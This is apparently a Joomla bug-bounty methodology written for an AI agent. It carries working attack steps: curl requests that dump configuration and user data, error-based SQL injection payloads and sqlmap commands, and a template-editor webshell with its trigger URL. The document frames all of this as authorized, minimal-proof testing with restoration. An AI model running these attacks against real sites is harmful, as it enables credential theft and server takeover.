---
technology: Joomla
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
last-refresh: 2026-12-15
family: web-platforms
evidence: "3 evidence files (see ../internal coverage ledger) — thin unit, upstream-heavy by design"
source: "field-mined from 3 engagements + 2026-12-02 web-research enrichment (Joomla Security Centre current-year advisories, NVD, upstream analyses); supplement 1 2026-12-15: 2015 com_contenthistory SQLi session-hijack + header object-injection history, 2024/2025 advisory gates, extension-install RCE variant, tool additions — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "field-mined from 3 engagements in the vault's evidence pool + upstream-verified 2026-11-12: developer.joomla.org security centre [20230201] (CVE-2023-23752: versions 4.0.0-4.2.7, improper access check in webservice endpoints, fixed 4.2.8), NVD CVE-2023-23752, Exploit-DB 42033 + Sucuri/Qualys analyses CVE-2017-8917 (com_fields list[fullordering] SQLi, Joomla 3.7.0 only), OWASP joomscan GitHub repo (perl scanner), docs.joomla.org 'How to check the Joomla version'. Honesty note: ZERO joomscan and ZERO com_fields exploitation in the evidence — both are upstream-provenance sections, flagged as such. Enriched 2026-12-02 (web research, additions-first): developer.joomla.org Security Centre 2026 core-advisory index (the webservice access-control/injection cluster — CVE-2026-21630 com_content order-clause SQLi fixed 5.4.4/6.0.4, CVE-2026-48958 com_fields webservice ACL fixed 5.4.7, CVE-2026-120653 webservice ACL, CVE-2026-127294/127295/127296 com_menus/category/com_config webservice ACL+disclosure fixed 5.4.11/6.2.1, CVE-2026-133347 file-cache PHP object injection fixed 5.4.12/6.2.2, CVE-2026-127297 formatted-text-logger race→RCE, CVE-2026-123214 web-installer missing auth, CVE-2026-126045 language-parameter LFI, CVE-2026-71573 CORS origin-validation fixed 5.4.8/6.1.3); sysevil CVE-2023-23752 code analysis (ParseApiRoute/ApiRouter.php public-param root cause; users + config/application endpoints and their fields); Exploit-DB 51334 field list; manual.joomla.org/docs.joomla.org Web Services API (X-Joomla-Token header, Joomla Token plugins, basic-auth disabled by default). Added: where-the-money-is triage table, VULNERABLE/SECURE code pairs (webservice ACL check, ORDER BY allowlist), noise/scope discipline, verified CVE quick table, coverage-closeout falsifiable claims, References trail. SUPPLEMENT 1 2026-12-15: CVE-2015-7297/-7858 com_contenthistory list[select] SQLi → #_session Super User session theft (NVD + Joomla Security Centre [20151001], 3.2.0–3.4.4 fixed 3.4.5, JoomHeist repo verified), CVE-2015-8562 HTTP User-Agent PHP object injection RCE (NVD, before 3.4.6 fixed 3.4.6, exploited in the wild; source's 'Jmail service' anecdote identified as garbled lineage of this CVE), CVE-2024-21726 content-filter XSS window (Joomla SC [20240205]: 3.7.0–3.10.14 / 4.0.0–4.4.2 / 5.0.0–5.0.2, fixed 3.10.15-elts / 4.4.3 / 5.0.3), CVE-2025-25226 framework database-package quoteNameStr SQLi with advisory gating (Joomla SC [20250401]: package 1.0.0–2.1.1 / 3.0.0–3.3.1, fixed 2.2.0 / 3.4.0, subclasses only), extension-install admin→RCE variant, droopescan/CMSeeK/nmap http-joomla-brute tool rows (READMEs/NSDoc verified) — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only."
---

Companion page: [[joomla|Joomla overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Joomla Bug Bounty Methodology

**Scope:** Joomla core — fingerprinting and version oracles, the **webservice API (`/api/`) as the recurring high-yield surface** (unauthenticated information disclosure, access-control bypass, and order-clause SQLi), administrator-to-RCE (template editor), and the credential loot chain (`configuration.php`, `#_users`). **Out of scope:** generic PHP misconfigurations (php-fpm unit), the MySQL server behind it (mysql unit), exhaustive third-party extension auditing (noted as a surface in the triage table and §6, but each JED extension is its own target with its own advisory trail).

**Authorization:** presume written permission. The CVE-2023-23752 dump and the 2026 webservice-ACL reads are reads — safe; template edits, custom-field creation, and any object-injection or installer-reinit path **modify site state** — restore the exact change after proof and record before/after in the report. State-changing actions below are gated explicitly.

## Where the money is (triage priority)

Joomla's bug economy has one dominant axis: **version → version-gated flaw → administrator → template editor → RCE.** Every unauth-to-admin chain is an RCE chain because the admin UI ships a PHP template editor. The webservice API is where the unauth half repeats, release train after release train.

| Priority | Class | Typical Joomla shape | Typical severity |
|---|---|---|---|
| 1 | Unauth webservice info disclosure → admin creds | `/api/index.php/v1/config/application?public=true` (CVE-2023-23752, 4.0.0–4.2.7); `com_config` webservice disclosure (CVE-2026-127296) | Critical (with working login/DB connect) |
| 2 | Admin → template-editor RCE | any admin credential → edit active template PHP → webshell under `/templates/<name>/` | Critical |
| 3 | Webservice access-control bypass | create/read/modify objects without the ACL (CVE-2026-120653, com_fields CVE-2026-48958, com_menus CVE-2026-127294, category CVE-2026-127295) | High–Critical (version-gated) |
| 4 | Webservice / order-clause SQLi | `com_content` articles endpoint, "improperly built order clauses" (CVE-2026-21630); legacy `com_fields` `list[fullordering]` (CVE-2017-8917, 3.7.0) | High–Critical |
| 5 | Credential loot (post-access) | `configuration.php` DB/mail creds; `#_users` bcrypt hashes → crack → SSH reuse | High |
| 6 | Server-side RCE primitives | file-cache PHP object injection (CVE-2026-133347); formatted-text-logger race (CVE-2026-127297); web-installer missing auth (CVE-2026-123214) | Critical (preconditions apply) |
| 7 | Third-party extension vulns | the JED long tail — SP Page Builder, JCE, Page Builder CK etc. carried the actively-exploited 2026 criticals; each is its own target | High–Critical |
| 8 | Stored/reflected XSS in admin components | 2026 cluster: com_finder, com_contact/com_newsfeeds names, HTMLHelper::link, form `showon` | Medium (needs context) |
| 9 | CORS / host / trust-boundary misconfig | improper CORS origin validation (CVE-2026-71573) | Medium |
| 10 | Fingerprint / version / info disclosure | generator meta, manifest version, Schema.org plugin leak, verbose errors | Low–Info |

Priorities 1–2 are the field-proven backbone (observed three times, two via the same CVE). Priorities 3–4 are the current-year repeat offenders — the webservice API has produced an access-control or injection advisory in nearly every 4.x/5.x/6.x maintenance release, so **treat `/api/` endpoints as the first thing to version-gate**, not an afterthought. Work the decision tree in order on a fresh target.

## Decision tree (one screen)

1. Generator meta / robots disallow set confirms Joomla → Phase 1 (version).
2. Version in 4.0.0–4.2.7 → Phase 2 (CVE-2023-23752 config dump) → creds → Phase 3.
3. Version inside any 2026 webservice window (≤ 5.4.10 / ≤ 6.2.0, etc.) → Phase 2.5 (webservice ACL/SQLi cluster) → object read/write or creds → Phase 3.
4. Version 3.7.0 exactly → Phase 5 (com_fields SQLi history) → hashes → Phase 3.
5. Any admin credential (dump, reuse, crack) → Phase 3 (template editor RCE).
6. Shell or DB access → Phase 4 (configuration.php + #_users loot).

## Phase 1 — Fingerprinting and version oracles

**Precondition:** an in-scope host you suspect is Joomla. **Goal:** confirm Joomla and pin the *exact* version, because every downstream CVE is version-gated to the patch level.

```bash
curl -s http://example.com/ | grep -i 'name="generator"'   # <meta name="generator" content="Joomla! - Open Source CMS">
curl -s http://example.com/robots.txt                       # Disallow: /administrator/ /components/ /modules/ /templates/ /api/ ...
curl -s http://example.com/administrator/manifests/files/joomla.xml | grep -i version
```

Expected: the generator meta is the single strongest tell (defenders often strip it — its *absence* does not clear Joomla, the other two signals do). The robots disallow block doubles as a directory map for fuzzing (observed: a 16-entry disallow list from nmap). The manifest returns `<version>X.Y.Z</version>` verbatim — **capture that line; it is the gate for every later claim.**

Version sources in reliability order:
- **`/administrator/manifests/files/joomla.xml`** `<version>` — observed, the standard 4.x oracle; present on hardened sites where `README.txt` is deleted.
- **root `README.txt`** — ships with the version header, deleted on hardened sites; its 404 pushes you to the manifest, its presence dates an unhardened install.
- **language manifests** — `language/en-GB/en-GB.xml` and `administrator/language/...` carry `<version>`, the documented fallback for older branches. (Note: the language-file layer is itself an attack surface — CVE-2026-126045 is an LFI through a language parameter in 1.6.0–5.4.10.)
- **Behavioral fallback** when all files are stripped: media asset paths (`/media/system/js/core.min.js?...`), the `/api/` application's presence (Joomla 4+ only), and admin-login page markup version-bracket the install even without a manifest.

Decision point: subdirectory installs (`/joomla/`) prefix every path — confirm the install root before concluding "no Joomla." A reachable `/installation/` directory is itself a finding (incomplete install, or the CVE-2026-123214 missing-auth web-installer window in 4.0.0–5.4.10) — probe `GET /installation/index.php`, do not run it.

**Evidence to capture:** the generator meta line, the manifest `<version>` response (status + body), and the robots disallow list. Report the exact version string and the CVE windows it falls inside; a screenshot of the manifest response is the cleanest proof a version claim can carry.

## Phase 2 — CVE-2023-23752: unauthenticated configuration dump (4.0.0–4.2.7)

Gate (verified advisory + NVD): **4.0.0 through 4.2.7**, fixed **4.2.8**. **Root cause** (verified code analysis): `ParseApiRoute` in `ApiRouter.php` fails to validate the `public` query parameter — the route's `$publicGets` flag defaults to *false*, but a request carrying `?public=true` is served without the access check. The patch removed the ability to use the `public` query parameter on API requests. Two endpoints matter:

```bash
# Endpoint A — database (and config) credentials, in plaintext
curl -s "http://example.com/api/index.php/v1/config/application?public=true" | jq .
# fields observed: sitename, editor, captcha, access, debug, dbtype, host, user, password, db, dbprefix, dbencryption

# Endpoint B — user PII (enumerate Super Users to target Phase 3)
curl -s "http://example.com/api/index.php/v1/users?public=true" | jq '.data[].attributes'
# fields observed: id, name, username, email, group_names
```

Expected shape (Endpoint A): a JSON document whose `attributes` include `user`/`password` (the DB credential set) and `host`/`db`/`dbprefix`. **Match on `"type":"application"` + a `"password":` key** — that is the confirmation signature. Endpoint B returns one object per user; the `group_names` field names which accounts are Super Users.

Observed runs: dump → `lewis:«password»` → `/administrator` login as Super User; the same CVE on a Windows-hosted install (dump fed a wider chain). The database password is a direct mysql-unit pivot even when it fails at `/administrator` (privileges differ).

Decision points:
- DB password works at `/administrator` → Phase 3 (template RCE). Confirm which account is Super User from Endpoint B first.
- DB password rejected at login but the host accepts it → mysql unit (the creds authenticate to MySQL even when the web app user differs).
- `?public=true` returns `401/403/404` or a non-credential body → out of window (4.2.8+), or the API application is disabled; pivot to Phase 2.5 (newer webservice windows) and Phase 5.

**Evidence to capture:** the full request line, the HTTP status, and the response body *with the password value redacted to its first/last character* — you do not need the cleartext secret in the report, only proof the endpoint returns it. The strongest single artifact is a working `/administrator` login (or `mysql` connect) built from the dumped credential, screenshotted. Do **not** iterate this across many hosts — one request per target proves the class.

## Phase 2.5 — The webservice API as a recurring surface (current-year cluster)

CVE-2023-23752 was not a one-off: the `/api/` application is Joomla's most repeatedly-broken surface. The 2026 maintenance line alone shipped an access-control or injection fix for it in release after release. **Version-gate each precisely against the manifest from Phase 1**, then test only the ones the target falls inside.

The Joomla Web Services API lives under `/api/index.php/v1/...`. Authenticated access uses a token in the **`X-Joomla-Token`** header (Joomla uses its own header because servers frequently strip `Authorization`); the token plugins ("API Authentication - Web Services Joomla Token" and "User - Joomla API Token") must be enabled and basic-auth is **disabled by default**. Most of the value, though, is on the *unauthenticated* paths below, where the access check is the bug.

| CVE | Endpoint / action | Affected | Fixed | Class |
|---|---|---|---|---|
| CVE-2023-23752 | `config/application` + `users` via `public=true` | 4.0.0–4.2.7 | 4.2.8 | unauth config/PII disclosure |
| CVE-2026-21630 | `com_content` articles endpoint — improperly built order clauses | 4.0.0–5.4.3, 6.0.0–6.0.3 | 5.4.4, 6.0.4 | SQL injection |
| CVE-2026-48958 | `com_fields` webservice — create custom fields without the ACL | 4.0.0–5.4.6, 6.0.0–6.1.1 | 5.4.7, 6.1.2 | access-control bypass (write) |
| CVE-2026-120653 | improper ACL checks in webservice endpoints | 4.0.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | access-control bypass |
| CVE-2026-127294 | `com_menus` webservice endpoint ACL | 4.0.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | access-control bypass |
| CVE-2026-127295 | target-category ACL in webservice endpoints | 4.0.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | access-control bypass |
| CVE-2026-127296 | `com_config` webservice endpoint | 4.0.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | information disclosure |

How to probe, safely and low-volume:
- **Enumerate the live endpoint set first.** `GET /api/index.php/v1/` and known component roots (`/v1/content/articles`, `/v1/users`, `/v1/config/application`, `/v1/menus`, `/v1/fields/fields/<context>`) return a JSON:API document or a `401/403` — the status difference *is* the map. A `200` where an ACL should sit (e.g. an articles read that returns unpublished/foreign content) is the finding.
- **Order-clause SQLi (CVE-2026-21630)** is the modern sibling of the `com_fields` `fullordering` bug: the injectable surface is the *ORDER BY structure*, reachable through the sort/ordering parameter the articles endpoint accepts. Probe with a single benign structural payload and diff ordering against the baseline (see §5 code pair); escalate to `sqlmap` only against an authorized, scoped target.
- **ACL-write bugs (CVE-2026-48958)** are state-changing — a single proof-of-creation (one custom field with a unique marker name) demonstrates the class; **delete it afterward and record the before/after**. Do not mass-create.

**Evidence to capture:** request line, status, and the specific document fields that should have required auth (foreign object IDs, unpublished content, config values). For a write bug, the created object's ID plus its deletion confirmation. Version-gate the write-up to the exact patch level ("5.4.9 ⇒ inside CVE-2026-48958 window 4.0.0–5.4.6? no — 5.4.7 fixed it").

## Phase 3 — Administrator → template editor RCE

**This is not a bug; it is the design.** The admin UI ships a PHP template editor, so **admin = RCE**, and every unauth-to-admin chain terminates here. State-changing by definition — gate it, prove minimally, restore.

1. Log in at `/administrator` (Phase 2/2.5 creds, cracked hashes, or reuse).
2. `System → Site Templates → <template> Details and Files` (observed templates: Cassiopeia on 4.x, Protostar on 3.x). Confirm the *active* template first (Templates → Styles shows the default) — editing an inactive template's file will not render.
3. Open a PHP file that renders on a public route — `error.php` (error pages) or `index.php` — append a minimal webshell; keep the original code intact.

```text
e.g. append to error.php:  forms of system($_REQUEST['cmd'])
trigger:  curl "http://example.com/templates/cassiopeia/error.php/error?cmd=id"   (observed shape)
```

4. Post-shell: read `configuration.php` (web root) for `$user/$password/$db` → MySQL pivot; loot `$log_path`/`$tmp_path` for path context. (Observed: the shell landed beside configuration.php and read it directly.)

Decision points:
- Template editor greyed out / files read-only → the install hardened file permissions or disabled the editor; pivot to a different RCE primitive (CVE-2026-133347 object injection, CVE-2026-127297 logger race) if the version gates allow, or stop at the credential finding.
- Super User vs. regular admin matters: template editing needs an account with the template-manager permission. Endpoint B of Phase 2 told you which account is Super User — use that one.

**Evidence to capture:** the exact file edited, the before hash, the appended lines, the single trigger request + its `id`/`whoami` output, then the **restore** (original content re-written, after-hash matching before-hash). Report the admin-credential acquisition path *separately* from the RCE it enabled — triagers rate them differently and the credential path is often the higher-value root cause. Never drop a persistent or password-protected shell; a single command-exec proof is the whole finding.

## Phase 4 — Credential loot chain

- **`configuration.php`** — the DB credential set (and mail creds); identical role to WordPress's `wp-config.php` (see the wordpress unit). Also carries `$secret` (the site's token-signing secret) and `$log_path`/`$tmp_path`.
- **`#_users` table** (post-DB): bcrypt `$2y$...` hashes → john/hashcat rockyou runs → reuse on SSH/host accounts (observed: the logan hash → cracked → SSH). The table prefix (`#_`) resolves to the `$dbprefix` from `configuration.php` or the config dump.
- **Super User list** — the administrator dashboard (and Phase 2 Endpoint B) names accounts (observed: lewis Super User vs logan regular); target the superuser for template access.
- **`#_user_keys` / token secrets** — if API tokens or MFA secrets are stored, they live in user-profile rows; treat any recovered secret as loot to report, not to expand access beyond the proof.

**Evidence to capture:** the path read, the field names recovered (redact values), and the single downstream auth that proves reuse (one SSH login, one MySQL connect). Crack hashes offline against your own copy — never online-guess against the live login.

## Phase 5 — 3.x-era history [upstream, not field]

- **CVE-2017-8917 — com_fields SQLi.** Gate (verified Exploit-DB/Sucuri/Qualys): **Joomla 3.7.0 exactly** (the `com_fields` component's public `list[fullordering]` parameter lacked filtering; fixed 3.7.1). Unauthenticated, error-based via `updatexml`/`extractvalue`:

```text
http://example.com/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml(null,concat(0x3a,database()),null)--
sqlmap -u "http://example.com/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" --risk=3 --level=5 -p list[fullordering] --dbs
```

  This is the *archetype* for priority-4: user input reaching an `ORDER BY` clause as structure, not a value. The 2026 `com_content` webservice SQLi (CVE-2026-21630, "improperly built order clauses") is the same failure one API generation later — when you meet a modern target, test the ordering parameter of every list endpoint, not just the legacy URL.

- **joomscan (OWASP)** — perl vulnerability scanner for Joomla misconfig/known-CVE sweeps; zero observed invocations (the observed chains enumerated manually per Phase 1), so its output should be treated as a lead list to re-verify by hand — same version-spoof caution as the wordpress unit's wpscan lessons.

## 6 — Code-level failure modes (VULNERABLE / SECURE)

Operators rarely hold Joomla core source, but when a target's third-party `com_*` extension *is* in scope (the JED long tail is the biggest real-world Joomla bounty surface), these are the two patterns the CVEs above keep demonstrating. They also tell you exactly what to send black-box.

**Webservice endpoint access control** — the root cause of CVE-2023-23752, CVE-2026-48958, CVE-2026-120653, and the com_menus/category/com_config cluster. A component's API controller must assert the ACL; forgetting it (or trusting a client-supplied `public`/access flag) is the whole bug class.

```php
// VULNERABLE — the API controller returns objects without an ACL assertion
class FieldsController extends ApiController
{
    protected function save($recordKey = null)
    {
        // no Factory::getUser()->authorise('core.create', 'com_fields') check
        return parent::save($recordKey);   // creates a field for any caller
    }
}

// SECURE — authority asserted before the action, foreign objects 404/403
class FieldsController extends ApiController
{
    protected function save($recordKey = null)
    {
        $user = $this->app->getIdentity();
        if (!$user->authorise('core.create', 'com_fields')) {
            throw new NotAllowed('You are not allowed to create fields', 403);
        }
        return parent::save($recordKey);
    }
}
```

Black-box test: send the create/read without a token (or with a minimal-privilege token) and watch for a `200` where a `401/403` belongs.

**ORDER BY injection** — CVE-2017-8917 (`list[fullordering]`) and CVE-2026-21630 (articles order clause). The value is escaped, but the *column/direction is structure* and escaping does not parameterize structure.

```php
// VULNERABLE — user controls ORDER BY structure, not just a value
$ordering = $app->input->get('list', [], 'array')['fullordering'] ?? 'a.created DESC';
$query->order($db->escape($ordering));          // escape() does NOT stop structural SQLi

// SECURE — map client choice onto a developer-owned allowlist
$allowed = ['created' => 'a.created', 'title' => 'a.title', 'hits' => 'a.hits'];
$dirs    = ['ASC', 'DESC'];
[$col, $dir] = array_pad(explode(' ', (string) $raw, 2), 2, 'ASC');
if (!isset($allowed[$col]) || !in_array(strtoupper($dir), $dirs, true)) {
    throw new \InvalidArgumentException('Invalid ordering');
}
$query->order($allowed[$col] . ' ' . strtoupper($dir));
```

Black-box test: send `...fullordering=a.created,(SELECT 1)` or an `updatexml()` structural payload and diff the response/ordering or read the error text (`SQL syntax`, `XPATH syntax error: ':<data>'`) against the baseline — a single request, no `--risk=3` sweep unless the program explicitly permits it.

## 7 — Noise and scope discipline (what NOT to do at volume)

The modern chain is *quiet by one request per step*; that is the whole discipline. Do not:

- **Run joomscan / a vuln scanner across the whole scope as a first move.** It spoofs version guesses, floods logs, and its findings still need manual re-verification per Phase 1. Fingerprint by hand, then probe only the endpoints the version gates in.
- **Iterate `?public=true` or an ACL probe across many hosts.** One request proves the class on one target; a loop is a mass-disclosure event you will have to disclose yourself.
- **Mass-create objects on an ACL-write bug.** One marker object, then delete it. Never bulk-write, never leave artifacts.
- **`sqlmap --risk=3 --level=5` unprompted.** That is a destructive, high-volume tool; use a single structural probe to confirm, and run the scanner only against an explicitly authorized, monitored target.
- **Drop persistent or shared webshells.** One command-exec proof, then restore the file to its original bytes.
- **Brute-force `/administrator` logins.** Crack recovered hashes offline against your own copy; online guessing is noise and often a RoE violation.
- **Treat third-party extensions as in-scope by default.** Each JED extension is its own program/target with its own advisory trail — confirm scope before auditing one.

## Verified CVE quick table (weighted to current-year)

Version-gate every row against the Phase 1 manifest. Older-than-a-year entries carry one line of context; the live techniques are the webservice and RCE classes.

| CVE | Component / vector | Affected | Fixed | Class / note |
|---|---|---|---|---|
| CVE-2023-23752 | `config/application` + `users` via `public=true` | 4.0.0–4.2.7 | 4.2.8 | unauth config/PII disclosure — the field-proven chain start |
| CVE-2026-21630 | `com_content` articles webservice order clause | 4.0.0–5.4.3, 6.0.0–6.0.3 | 5.4.4, 6.0.4 | SQL injection — live order-clause class |
| CVE-2026-48958 | `com_fields` webservice create-without-ACL | 4.0.0–5.4.6, 6.0.0–6.1.1 | 5.4.7, 6.1.2 | access-control write bypass |
| CVE-2026-120653 | webservice endpoints ACL | 4.0.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | access-control bypass |
| CVE-2026-127294 | `com_menus` webservice ACL | 4.0.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | access-control bypass |
| CVE-2026-127295 | target-category ACL in webservice endpoints | 4.0.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | access-control bypass |
| CVE-2026-127296 | `com_config` webservice disclosure | 4.0.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | information disclosure |
| CVE-2026-133347 | file-cache guard PHP object injection | 1.5.0–5.4.11, 6.0.0–6.2.1 | 5.4.12, 6.2.2 | **RCE** — workaround: use a non-`File` cache handler |
| CVE-2026-127297 | formatted-text logger race | 3.6.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | **RCE** (race) |
| CVE-2026-123214 | web installer missing authentication | 4.0.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | authentication bypass |
| CVE-2026-123210 | `com_media` rename/copy file-extension check | 4.0.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | unrestricted upload |
| CVE-2026-126045 | language-parameter local file inclusion | 1.6.0–5.4.10, 6.0.0–6.2.0 | 5.4.11, 6.2.1 | LFI |
| CVE-2026-71573 | improper CORS origin validation | 4.0.0–5.4.7, 6.0.0–6.1.2 | 5.4.8, 6.1.3 | CORS trust-boundary |
| CVE-2017-8917 | `com_fields` `list[fullordering]` SQLi | 3.7.0 only | 3.7.1 | legacy archetype of the order-clause class |

Notes: CVE-2026-133347 and CVE-2026-127297 are RCE but carry preconditions (cache handler set to `File`; a race window) — treat as "report-with-working-PoC or not at all," not as blind claims. The 2026 XSS cluster (com_finder, com_contact/com_newsfeeds names, `HTMLHelper::link`, form `showon`, com_guidedtours, com_contenthistory) is real but mostly needs an authenticated context or stored input — medium-tier, version-gate before claiming. Actively-exploited 2026 criticals in third-party builders (SP Page Builder, Page Builder CK) are extension targets, not core — confirm scope. Audit the *deployed* version against this table, not a changelog assumption: a site reporting `5.4.5` is inside CVE-2026-48958 (≤ 5.4.6) *and* CVE-2026-21630 (≤ 5.4.3? no — 5.4.5 > 5.4.3, so out of the SQLi window) — do the arithmetic per row.

## Disclosure notes

- **Version-gate every claim** to the patch level: "4.2.6 ⇒ CVE-2023-23752 applies (4.0.0–4.2.7)" — quote the manifest response as evidence; a 3.7.1+ site is out of the com_fields window entirely, a 5.4.11+ site is out of the whole 2026 webservice cluster.
- **The config dump exposes credentials without any file write** — rate it critical-with-proof (working login or DB connect), informational otherwise. The same rule applies to the 2026 disclosure endpoints: the finding is the *data that should have required auth*, demonstrated with one request.
- **Separate the credential-acquisition path from the RCE it enabled** — report them as two findings (or one chain with two clearly-labelled stages); triagers rate the unauth root cause higher than the by-design admin RCE.
- **Template edits and ACL-writes: restore and prove restoration** — record before/after hashes, delete any created object, and state in the report that the change was reverted.
- **RCE primitives (object injection, logger race, installer):** report only with a working, minimal PoC and the exact precondition that made it reachable; do not claim them from version-match alone.

## Appendix A — Tool mapping (prose)

- **curl** — generator/robots/manifest fingerprinting, the CVE-2023-23752 dump, the 2026 webservice ACL/disclosure probes, webshell triggers; `jq` to parse the JSON:API documents.
- **nmap** (`-sC -sV`) — http-generator and http-robots script output fingerprint Joomla before any page visit.
- **sqlmap** — com_fields `list[fullordering]` (3.7.0) and the com_content order-clause (CVE-2026-21630) injections — authorized, scoped targets only; confirm by hand with a single structural probe first.
- **joomscan** (OWASP, perl) — historical scanner; verify its findings manually (upstream-only, zero observed use); do not run it scope-wide as a first move.
- **john / hashcat** — bcrypt `$2y$` user hashes from `#_users`, cracked offline against your own copy.
- **searchsploit** — Joomla core/extension exploit cross-check keyed on the exact version from Phase 1.
- **mysql client** — post-`configuration.php` (or post-config-dump) database pivot (mysql unit).

## Appendix B — Coverage closeout: falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you actively tried to *disprove* — a claim you attacked and could not break is evidence; a ticked box is not. For each, record the method, the request, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The `/api/` application leaks config or PII unauthenticated | `config/application?public=true` and the 2026 disclosure endpoints return `401/403/404`, no credential/PII body (Phase 2, 2.5) |
| A webservice endpoint serves or writes objects without the ACL | every unauth/low-priv create, read, and list is refused (Phase 2.5, §6) |
| A list/ordering parameter reaches an `ORDER BY` as structure | structural payloads produce no ordering change, no SQL error (Phase 5, §6) |
| The exact version falls inside a live CVE window | the manifest version sits above every fixed-in threshold in the quick table |
| An administrator credential is reachable (dump, reuse, crack) | no config dump, no reused password, no crackable hash yields admin (Phases 2–4) |
| Admin access leads to code execution | template editor is disabled/read-only and no version-gated RCE primitive applies (Phase 3) |
| Recovered DB creds pivot to the host | the credential authenticates nowhere beyond the single documented use (Phase 4) |

The claim you can rarely close from outside: whether a third-party extension on the install carries its own advisory — name it as a per-extension residual, scoped to its own program, not a core property.

## References

- Joomla Security Centre — core advisory index — https://developer.joomla.org/security-centre.html
- Joomla Security Centre [20230201] / NVD CVE-2023-23752 (webservice improper access check, 4.0.0–4.2.7, fixed 4.2.8) — https://nvd.nist.gov/vuln/detail/CVE-2023-23752
- sysevil, "Analysis of Joomla CVE-2023-23752" (ParseApiRoute/ApiRouter.php `public` param; config + users endpoints) — https://sysevil.github.io/posts/analysis-joomla-cve-2023-23752
- Exploit-DB 51334, Joomla 4.2.8 unauthenticated information disclosure (users/config field list) — https://www.exploit-db.com/exploits/51334
- Qualys ThreatProtect, CVE-2023-23752 analysis — https://threatprotect.qualys.com/2023/02/22/joomla-webservice-endpoints-improper-access-control-vulnerability-cve-2023-23752/
- Joomla Security Centre [20260302] CVE-2026-21630 (com_content articles order-clause SQLi, fixed 5.4.4/6.0.4) — https://developer.joomla.org/security-centre/1028-20260302-core-sql-injection-in-com-content-articles-webservice-endpoint.html
- Joomla Security Centre, CVE-2026-48958 (com_fields webservice ACL, create without authority, fixed 5.4.7/6.1.2) — https://developer.joomla.org/security-centre.html
- Joomla Security Centre, CVE-2026-120653 / CVE-2026-127294 / CVE-2026-127295 / CVE-2026-127296 (webservice ACL + com_config disclosure, fixed 5.4.11/6.2.1) — https://developer.joomla.org/security-centre.html
- Joomla Security Centre, CVE-2026-133347 (file-cache PHP object injection, fixed 5.4.12/6.2.2) — https://developer.joomla.org/security-centre.html
- Joomla Security Centre [20260802] CVE-2026-71573 (improper CORS origin validation, 4.0.0–5.4.7/6.0.0–6.1.2, fixed 5.4.8/6.1.3) — https://developer.joomla.org/security-centre/1069-20260802-core-improper-cors-origin-validation.html
- Exploit-DB 42033 / Sucuri / Qualys, CVE-2017-8917 (com_fields `list[fullordering]` SQLi, 3.7.0 only, fixed 3.7.1) — https://www.exploit-db.com/exploits/42033
- Joomla Web Services documentation — token auth (`X-Joomla-Token`), Joomla Token plugins, basic-auth disabled by default — https://manual.joomla.org/docs/general-concepts/webservices/
- OWASP joomscan — https://github.com/OWASP/joomscan
- docs.joomla.org, "How to check the Joomla version" (manifest / README / language-file version sources) — https://docs.joomla.org/How_to_check_the_Joomla_version%3F

## Supplement 1 — 2026-12-15 (aw-junaid/bug-bounty deltas, additions-only)

Diff verdict: the source's fingerprinting and version oracles map to Phase 1 (manifest, README.txt, language manifests), the config dump and webservice surface to Phases 2/2.5, admin→RCE to Phase 3, credential loot to Phase 4, and the com_fields order-clause SQLi to Phase 5/§6; joomscan is already carried (Phase 5, §7, Appendix A). About thirteen of its concrete claims were already covered; six deltas survived and are written below — the 2015 core SQLi/object-injection history and the 2024/2025 advisory gates the earlier ingest left unmapped. Every CVE and version gate verified against NVD records and the Joomla Security Centre advisories at write time; rewritten in vault voice, facts only.

1. **CVE-2015-7297 / CVE-2015-7858 — com_contenthistory SQLi with live-session theft (Joomla 3.2.0–3.4.4, fixed 3.4.5).** The `list[select]` GET parameter of `index.php?option=com_contenthistory&view=history` is concatenated into the query as structure — error-based extraction via `floor(rand(0)*2)` duplicate-key errors or `extractvalue`, same structural-injection failure as §6. The escalation that made this the 2015 mass-exploitation chain: resolve the table prefix (Phase 2 dump, or from an error), read `#_users` rows with `group_id=8` (Super Users), then read **live session IDs from `#_session`** and set the session cookie directly — administrator access without ever touching a password, so neither hash cracking nor lockouts enter the chain. JoomHeist (kaotickj/JoomHeist) automates the whole path; Metasploit carries gather/exploit modules for the same bug. Version-gate first — a 3.x-era target this old is itself the finding — and note the Phase 5 rules still apply: one extraction proves the class, no table dumps.
2. **CVE-2015-8562 — HTTP-header PHP object injection, unauthenticated RCE (1.5.x/2.x/3.x before 3.4.6, fixed 3.4.6).** The `User-Agent` (and `X-Forwarded-For`) header reaches a `unserialize()` path in session/user handling — a crafted serialized payload chains to arbitrary PHP execution with zero authentication, one request, no login surface involved. NVD records it as exploited in the wild at disclosure. On any pre-3.4.6 target this outranks everything else in the quick table. Trap note for future source triage: circulated study notes garble this CVE into a "Joomla Jmail service exploitation / mailer replaced via User-Agent" anecdote — the verified mechanism is exactly this header object injection; there is no separate Jmail vulnerability to hunt.
3. **CVE-2024-21726 — content-filter XSS, a wide legacy window (3.7.0–3.10.14, 4.0.0–4.4.2, 5.0.0–5.0.2; fixed 4.4.3 / 5.0.3, 3.10.15 on the ELTS branch).** Inadequate filtering inside the filter code itself — extends the priority-8 XSS-cluster note with an older, broader window; re-gate targets pinned between those bounds before claiming any of the 2026 XSS rows.
